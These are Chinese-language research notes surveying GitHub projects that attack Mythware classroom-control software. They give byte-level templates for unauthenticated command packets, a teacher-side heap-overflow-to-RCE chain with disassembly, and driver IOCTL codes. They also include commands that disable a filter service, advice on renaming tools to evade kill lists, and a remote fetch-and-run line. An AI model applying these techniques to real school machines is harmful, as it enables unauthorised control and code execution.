# GitHub 极域（Mythware）相关开源项目盘点

> 核实时间：2026-12-06 06:55–07:10（GitHub REST API + raw 源码直读，全部数字为当日实测）
> 目的：为 ovp-mythware 找可复用的协议知识与现成实现，不是找"能用的破解软件"

---

## 〇、结论（先看这五条）

1. **网上那份清单漏了最该看的两个**：
   - `ht0Ruial/Jiyu_udp_attack`（**423★**）——证明 4705 上的 `DMOC` 命令**不需要任何握手/认证**，直接单播到 `学生IP:4705` 就能执行命令、关机、重启、发消息、反弹 shell。
   - `wuwell8972022/MythwareTeacherVuln-2016` ——**唯一打到教师端**的项目：UDP 4705 块协议堆溢出 + TCP 4806 无认证任意文件上传 → RCE。**我已用我们自己的 `captures\bin\LibBaseTrans.dll` 逐指令复核，它写的 RVA 全部成立。**
2. `CLRA-org/SCA` 是**空仓库**（0 KB、已归档），清单里把它当工具有误导。
3. 除了 MythwareTeacherVuln-2016，其余全是**学生端逃跑/反控**方向（杀进程、屏蔽广播、防截屏、解网络限制），与我们"教师端冒充"是镜像关系，价值在**protocol 细节**而非功能。
4. **对我们项目最重要的一条结论翻转**：学生端"挂到谁"要 4705 通道握手（CANC→KACA→WACA），但**下发命令不需要**——`DMOC` 报文直接单播到学生 4705 就执行。成品因此可以拆成两件独立的事：**归属（通道）+ 控制（DMOC）**，后者根本不用赢通道。
5. `pztsdy/JiyuNetFilterFilter` 名字有误导：它不是包过滤器，而是极域自家内核驱动 `\\.\tdnetfilter` 的 **IOCTL 客户端**，用来改教师的"网络控制"黑白名单（IOCTL `0x120008` 白 / `0x12000c` 黑 / `0x120018` 重置）。

---

## 一、核实过的仓库（16 个，数字为当日 API 实测）

| 仓库 | ★ | 语言 | 最近推送 | 状态 | 实质 |
|---|---|---|---|---|---|
| `imengyu/JiYuTrainer` | 1020 | C | 2021-12-03 | **已归档** | 最出名的一个：广播自动窗口化、破解卸载/管理密码、防控制 |
| `ht0Ruial/Jiyu_udp_attack` | **423** | Python | 2022-01-29 | 活跃 | **4705 `DMOC` 无认证直发**：命令执行/关机/重启/发消息/反弹 shell/脱离屏幕控制 |
| `BengbuGuards/MythwareToolkit` | 255 | C++ | 2026-11-22 | 活跃 | 学生端综合工具箱：杀/恢复极域、广播窗口化、动态密码计算器、解网络/U盘限制、防截屏、UIAccess 提权部署 |
| `whatk233/FuckMythware` | 27 | AutoIt | 2020-07-02 | 已归档 | 早期辅助脚本 |
| `Cookie987/CloudClassUtility` | 23 | VB.NET | 2024-02-15 | 活跃 | 一键结束云课堂/极域/红蜘蛛进程 |
| `arlenWKX/ClassPlusPlus` | 16 | Python | 2022-09-02 | 活跃 | 提升使用体验（topics: jiyu/mythware/udp） |
| `KARPED1EM/E-AntiMythware` | 14 | — | 2025-10-03 | 已归档 | 易语言老工具，作者自称"just nostalgia" |
| `RhmpzYYX/JiYuKiller` | 11 | C | 2019-03-24 | 停更 | 极域杀手，C，7 KB，只对老版本 |
| `shkouyo/mythgone` | 4 | Go | 2025-10-17 | 已归档 | Go 写的反控，README 里挂了 dotcubecn 的 **v6.0 UDP 报文分析 gist** |
| `pztsdy/JiyuNetFilterFilter` | 4 | C++ | 2025-10-19 | 活跃 | **`\\.\tdnetfilter` IOCTL 客户端**（改网络控制黑白名单），只对 2016/6.0 版 |
| `CLRA-org/SCA` | 4 | C# | 2025-10-26 | 已归档 | **空仓库（0 KB）** |
| `bcsyzwqhz/anti-red-spider` | 3 | C++ | 2025-09-25 | 活跃 | 5 KB，"专治极域/红蜘蛛" |
| `LaplaceOrange/MythwareKiller` | 3 | C++ | 2025-11-07 | 活跃 | 便携无界面，屏幕角落手势触发，杀/挂起/广播窗口化 |
| `nth-elementary/evdesk` | 3 | C++ | 2021-05-05 | 停更 | 给极域写的虚拟桌面 |
| `wuwell8972022/MythwareTeacherVuln-2016` | 2 | Python | **2026-12-02** | 活跃 | **教师端 RCE 链**：4705 块溢出 + 4806 无认证上传 |
| `Qrasa510/MythwareKillerX` | 2 | C# | 2025-11-23 | 活跃 | 无描述，Killer 衍生 |

> 检索口径：GitHub Search API `q=mythware|极域|jiyu|topdomain|电子教室` 去重后 78 个仓库，按星级取头部 + 逐个 `/repos` 核实元数据。搜索 API 无认证配额约 10 次/分钟，第 7 个查询起被限流，故未穷尽。

---

## 二、对"那份清单"的逐条订正

| 清单说法 | 核实结果 |
|---|---|
| `LaplaceOrange/MythwareKiller` 功能全面、更新较新 | ✅ 真实，2025-11-07 推送，C++，GPL-3.0；但只有 3★、19 KB，是**单文件小工具**，不是"全面" |
| `RhmpzYYX/JiYuKiller` 经典、2019 年、针对 4.0~6.0 | ✅ 真实，2019-03-24 最后推送，C，7 KB，无 LICENSE |
| `bcsyzwqhz/anti-red-spider` 通用对抗、GPL-3.0 | ✅ 真实，3★，5 KB，2025-09-25 推送 |
| `BengbuGuards/MythwareToolkit` 综合性机房运维工具箱 | ✅ 真实，**255★**，2026-11-22 还在推，39 个文件（含 hooks/psd/bypass 模块），README 附录信息量极大 |
| `CLRA-org/SCA` 图形化破解机房管理 | ⚠️ 仓库存在但 **0 KB 且已归档**，等于空壳 |
| `imengyu/JiYuTrainer` 已停更、可参考 | ✅ 真实，**1020★ / 145 fork**，2021-12 归档，MIT |
| — | ❌ **漏了 `ht0Ruial/Jiyu_udp_attack`（423★）**——本清单里对协议最有用的一篇 |
| — | ❌ **漏了 `wuwell8972022/MythwareTeacherVuln-2016`**——唯一攻击教师端的完整链 |
| — | ❌ 漏了 `pztsdy/JiyuNetFilterFilter`（tdnetfilter IOCTL） |
| — | ❌ 漏了 `shkouyo/mythgone` 及其挂的 **dotcubecn v6.0 UDP 报文分析 gist** |

---

## 三、技术要点（按对我们的价值排序）

### 1. 4705 的 `DMOC` 命令层无认证（最高价值）

`ht0Ruial/Jiyu_udp_attack` 的发送函数只有一句：

```python
client = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
client.sendto(payload, (i, args.p))     # 默认 p=4705
```

**没有 CANC，没有 KACA/WACA，没有前置握手**。它把 `DMOC` 报文直接单播到学生 `IP:4705`，学生就执行。这解释了为什么它 423★ 用了五年还在被 fork。

报文模板来自 dotcubecn 的 gist（v6.0 UDP 分析，逐字节标注）：

| 功能 | 总长 | 关键偏移 |
|---|---|---|
| 发送消息 | 954 B | `0x00` `DMOC` · `0x04` `00000100` · `0x08` len · `0x0C` GUID · `0x1C` 教师 IP（4B 网络序）· `0x38` 起 UTF-16LE 消息串 |
| 执行命令 | 906 B | 同上，字符串在 `+0x242`（Python 里 `index=578`），内容是 `<WINSYSDIR>\cmd.exe` 这类命令 |
| 关机 | 582 B | `+0x34` 的 tag 位不同（`14 00 00 10`） |
| 重启 | 582 B | `+0x34`（`13 00 00 10`） |
| 关闭应用程序 | 582 B | `+0x34`（`02 00 00 10`） |
| 设置登录模式 | 0x2F 负载 | `+0x40` 自动登录开关、`+0x44` 频道 ID |

> 与我们已经逆向的签到帧（`DMOC` 0x1B/6，450 B）是同一个信封：28 字节事务头 + 负载。区别只在 `+0x34` 起的功能标签与负载布局。

**这条直接改变我们成品的边界**：通道握手决定"学生认谁是教师"（归属、点名、广播归属），`DMOC` 决定"能不能指挥这台机器"（命令、开关机、消息）。两者互不依赖。

### 2. 教师端 RCE 链（我已用自己的 DLL 复核）

`docs/protocol.md` / `docs/vulnerability.md` 给的入口与溢出，与 `captures\bin\LibBaseTrans.dll` 完全对得上：

```asm
; RVA 0x1560  CBlockPacketHandler::ProcessPacket
10001589  83f81c              cmp  eax, 0x1c            ; len >= 0x1c
10001592  813e4b434c42        cmp  dword [esi], 0x424c434b   ; 'KCLB'
1000159A  83f83d              cmp  eax, 0x3d            ; len >= 0x3d
1000159F  8b4e38              mov  ecx, [esi+0x38]      ; data_len
100015A5  83c13d              add  ecx, 0x3d
100015A8  3bc1                cmp  eax, ecx             ; len >= data_len+0x3d
; RVA 0xDCF0  CBlockRecverTransaction::ProcessBlock
1000DD31  8b4704              mov  eax, [edi+4]         ; total_size
1000DD4F  05ff030000          add  eax, 0x3ff
1000DD54  c1e80a              shr  eax, 0xa              ; blocks = (total+0x3ff)>>10
```

与其文档描述逐字一致：`memcpy(buf + index*0x400, pkt+0x3c, data_len)` 只查 `index < blocks`，**不查 `data_len <= 0x400`，也不查 `index*0x400 + data_len <= total_size`**。

要点摘录（对方实测于 2.7.0.13488，与我们同版本）：
- 块包 1440 B、头 `0x3c`；`total_size=1, index=0, data_len=1379` → 越界 1378 B；
- 连续不同 GUID 发可稳定打崩 TeacherMain（**他们实测 50 包就崩 2.07 构建**）；
- 控制流：覆盖相邻事务 vtable → `V=0x667310`（= `TeacherMain.exe` 的 `WinExec` IAT `0x66731c` − `0xc`）→ 触发包 `0x1c` 字节 `call [H->vtable+0xc]`；
- 触发包**不以 `KCLB` 开头**：`LibComLayer` 分发器先按 `+0xc` GUID 找事务，命中即 `call [vtbl+0xc]`，没命中才看 magic；
- 命令被 `+4` 的版本字段 `00 00 01 00` 自带 NUL 截断 → **最多 4 字符**，必须先用 4806 上传一个 4 字符名的 stager；
- 4806 无认证：`BROW`/`CREATE`/`WRITE`/`OPEN`，12 字节帧头；写完用 `SO_LINGER(1,0)` 发 RST 规避响应路径崩溃；同名文件不截断；
- 结论：**上传必崩一次**，只能等教师重启后再打触发。

> ⚠️ 对我们是纯参考：`.108` 是唯一教师机，把它打崩等于实验场毁掉。**任何块包实验都不许在 `.108` 上做**，只能在离线副本或用 `-DryRun`。

### 3. `tdnetfilter` 的 IOCTL 面

```c
#define DEVICE_NAME          L"\\\\.\\tdnetfilter"
#define IOCTL_SET_WHITELIST  0x120008   // Mode 1 排除
#define IOCTL_SET_BLACKLIST  0x12000c   // Mode 2 包含
#define IOCTL_SET_RESET      0x120018   // Mode 0 重置
// payload 0x98 字节：char szListName[0x94]; DWORD count; DWORD ip[0x31]
```
教师端的"网络控制"是**内核驱动**在拦，不是防火墙规则。想绕或想复用，入口是这条设备。对我们意味着：`channel_drain` 那种"在栈上按 IP 丢包"的做法与它无关，不冲突。

### 4. 学生端逃跑手法（镜像参考）

`MythwareToolkit` README 附录里几条环境事实值得记：
- 防截屏要 **UIAccess**：exe 必须签名 + 证书受信 + **必须放在 `C:\Program Files\` 下**，否则一直弹"从服务器返回了一个参照"；
- 解 U 盘限制：`sc stop TDFileFilter && sc delete TDFileFilter`；
- 防教师强制关机：删极域目录下 `Shutdown.exe`；
- 极域/机房助手会按**进程名+窗口名**匹配杀进程（名单含 `极域`、`Killer.exe`、`进程`、`任务管理` 等），命中即蓝屏 → **我们在学生机上落地工具必须改名换窗口标题**。

---

## 四、对我们项目的影响

1. **成品拆成两层，各自独立验收**
   - 归属层（已实现，待活化）：`channel_spoof.ps1` 的 CANC→KACA→WACA + `channel_drain.ps1` 排空旧通道；
   - 控制层（现成可抄）：`DMOC` 直发 4705，无需握手。
2. **三条实验室验证清单（按顺序）**
   - V1 对 `.165` 单发"执行命令"`DMOC`（命令写 `cmd.exe /c echo`），抓包 + 学生端进程/文件证据。**不碰通道、不碰教师端**，风险最低。
   - V2 对 `.165` 发"发送消息"`DMOC`，看是否弹窗（软证据）。
   - V3 通道接管（原计划），验证"归属"是否真能改到 `.157`。
3. **永远不做**：对 `.108` 发 1440 B 块包（必崩）、对生产教师机做任何溢出验证。

---

## 五、可复用清单

| 用途 | 仓库 | 直接拿什么 |
|---|---|---|
| 4705 `DMOC` 命令模板 | `ht0Ruial/Jiyu_udp_attack` | 六段字节模板 + 字符串偏移（`-msg` @0x38、`-c` @0x242） |
| 报文逐字段注解 | dotcubecn gist `57bdd9578f105f20009cc6fd2b64f4da` | 五种 DMOC 功能的偏移表 |
| 教师端漏洞地址 | `wuwell8972022/MythwareTeacherVuln-2016` | `docs/protocol.md`（块包/4806 帧格式）、`docs/vulnerability.md`（RVA 与 vtable） |
| 网络限制驱动 | `pztsdy/JiyuNetFilterFilter` | `\\.\tdnetfilter` 三个 IOCTL + 0x98 结构体 |
| 学生端对抗面清单 | `BengbuGuards/MythwareToolkit` | 附录：TDFileFilter、Shutdown.exe、UIAccess 部署条件、进程名黑名单 |

---

## 附二：源码级核实（2026-12-06 07:20 补）

之前只核了元数据，这里补上两个"杀手"类项目的**源码级结论**，避免被 README 的功能清单误导。

### `LaplaceOrange/MythwareKiller`（15 个文件，无协议层）

关键词扫描（`main.cpp` 12,878 字符 / `ToolBox.cpp` 4,497 / `keyboardProtect.cpp` 4,737 / `start.ps1` 17,723）结果：

| 关键词 | 命中 |
|---|---|
| `socket` / `sendto` / `recvfrom` / `udp` / `UDP` | **0** |
| `4705` / `5512` / `DMOC` / `KCLB` / `CANC` / `WACA` | **0** |
| `pssuspend` | 1（main.cpp）+ 1（ToolBox.cpp） |
| `StudentMain` | 6（main.cpp）+ 3（ToolBox.cpp） |
| `SetWindowPos` / `SetWindowLong` | 1 / 2（main.cpp） |
| `GetAsyncKeyState` | 2（main.cpp，四角手势） |
| `TDFileFilter` | 4（ToolBox.cpp，解 U 盘限制） |
| `DeviceIoControl` | 1（keyboardProtect.cpp，防键盘锁走驱动） |

实现方式（README 解出 + 源码印证）：启动自动取极域 PID / 安装路径 / 屏幕分辨率；**鼠标四角 + 左右键同按**触发 —— 左上终止、左下挂起（调捆绑的 `pssuspend64.exe`）、右上全屏广播窗口化、右下重启并重取 PID；`keyboardProtect.exe` 用 `DeviceIoControl` 打键盘锁驱动；分发方式是 `irm https://myth.fsy.qzz.io/start.ps1 | iex` 远程加载到 `%UserProfile%\MythwareKiller`。

**判定：纯进程/窗口层工具，零协议代码，对我们"教师端冒充"无情报价值。** 唯一可用的是两条现场事实：极域的键盘锁在驱动层（`DeviceIoControl`）、U 盘限制是 `TDFileFilter` 服务。

### `imengyu/JiYuTrainer`（543 文件，仍无协议层）

`JiYuTrainerHooks.cpp`（71,657 B）实测**不含任何 5 位以上十六进制字面量**，无特征码、无 `VirtualProtect` 改 `.text`、无 `WriteProcessMemory` 改字节；31 条 hook 全在 Win32 边界（user32/kernel32/gdi32/dwmapi/FltLib + 极域自带 `LibJPEG20`）。`LibBaseTrans`（73 个导入符号）、`LibNET30`（41 个）、`ws2_32!recv/send` **一条没 hook**。

**判定：它是"可见性层"的对手，不是"归属层"的对手。** 它的 hook 表反推不出 `client+0x23BC` / `endpoint+0x65C` 的写入点——那条路只有我们自己的静态逆向有。

### 结论：16 个仓库里真正有技术增量的只有 3 处半

| 增量 | 来源 | 内容 |
|---|---|---|
| 协议报文 | `ht0Ruial/Jiyu_udp_attack` + dotcubecn gist | 4705 `DMOC` 六种功能逐字节模板（已落地 `dmoc_packets.psd1`） |
| 教师端漏洞 | `wuwell8972022/MythwareTeacherVuln-2016` | 块溢出 + 4806 上传链（RVA 已用我方 DLL 复核） |
| 驱动 IOCTL | `pztsdy/JiyuNetFilterFilter` | `\\.\tdnetfilter` 三个 IOCTL + 0x98 结构 |
| 半处 | `BengbuGuards/MythwareToolkit` 附录 | `TDFileFilter`、`Shutdown.exe`、UIAccess 三条件、机房助手密码算法 |

其余全是进程/窗口层的"学生端逃跑"，与我们的方向镜像，读了不亏但抄不了。

## 附：本次核实用的命令（可复现）

```powershell
# 元数据（走本机 Clash 代理 127.0.0.1:7897）
python -c "urllib + ProxyHandler 访问 https://api.github.com/repos/<owner>/<repo>"
# 源码/文档直读（不占 API 配额）
https://raw.githubusercontent.com/<owner>/<repo>/HEAD/<path>
# RVA 复核
capstone 反汇编 captures\bin\LibBaseTrans.dll 的 RVA 0x1560 / 0xdcf0
```
